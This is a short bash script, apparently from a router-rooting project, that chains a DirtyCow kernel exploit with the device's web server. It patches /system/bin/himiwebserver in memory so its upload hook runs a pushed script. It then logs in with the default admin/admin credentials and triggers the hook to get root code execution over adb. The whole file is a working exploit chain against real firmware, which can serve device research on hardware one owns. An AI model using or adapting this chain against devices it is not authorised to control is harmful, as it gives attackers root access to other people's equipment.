#!/usr/bin/env bash
# Run a shell script as root on the router over adb, using the DirtyCow page-cache patch
# of /system/bin/himiwebserver (the device's own "chown system system %s" upload hook is
# replaced by "sh /data/local/tmp/x"). Nothing on /system is ever written to disk.
#
# The stock web server is single-threaded and blocks until the script finishes, so scripts
# must not hang: background long-running commands and collect output in a file.
#
# Needs dcow (built from tools/dcow.c) and tools/patch.bin pushed to /data/local/tmp first.
# Usage: tools/device-root.sh script.sh
set -euo pipefail
SCRIPT="$1"
PORT="${ROOT_PORT:-18092}"
OUT=/data/local/tmp/root-out.txt

adb push "$SCRIPT" /data/local/tmp/x >/dev/null
adb shell "rm -f $OUT; /data/local/tmp/dcow /system/bin/himiwebserver /data/local/tmp/patch.bin 22 0xefbf >/dev/null 2>&1 || true"
adb forward "tcp:$PORT" tcp:8000 >/dev/null

# fresh session each time: the stock API caps the number of concurrent sessions
SESSION=$(curl -s -m 15 -X POST "http://127.0.0.1:$PORT/himiapi/json" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -d '{"cmdid":"login","username":"admin","password":"admin"}' | sed 's/.*"session":"\([^"]*\)".*/\1/')

# any upload triggers the patched hook; use the 22-byte patch itself as the payload
curl -s -m 60 -o /dev/null -X POST "http://127.0.0.1:$PORT/upload" \
  -H "Authorization: $SESSION" -F "file=@$(dirname "$0")/../tools/patch.bin;filename=trig.bin"

echo "script finished; output on device: $OUT (chmod 666 it from your script to read it back)"
